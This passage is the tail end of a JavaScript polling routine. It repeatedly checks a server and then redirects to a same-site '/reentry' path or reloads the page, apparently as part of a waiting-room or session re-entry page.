            try{ location.replace("/reentry?next="+(new Date().getTime())); }catch(e){ location.reload(); }
          } else { setTimeout(poll, 2500); }
        }
      };
      x.send(null);
    }catch(e){ setTimeout(poll, 3000); }
  }
  setTimeout(poll, 1200);
}
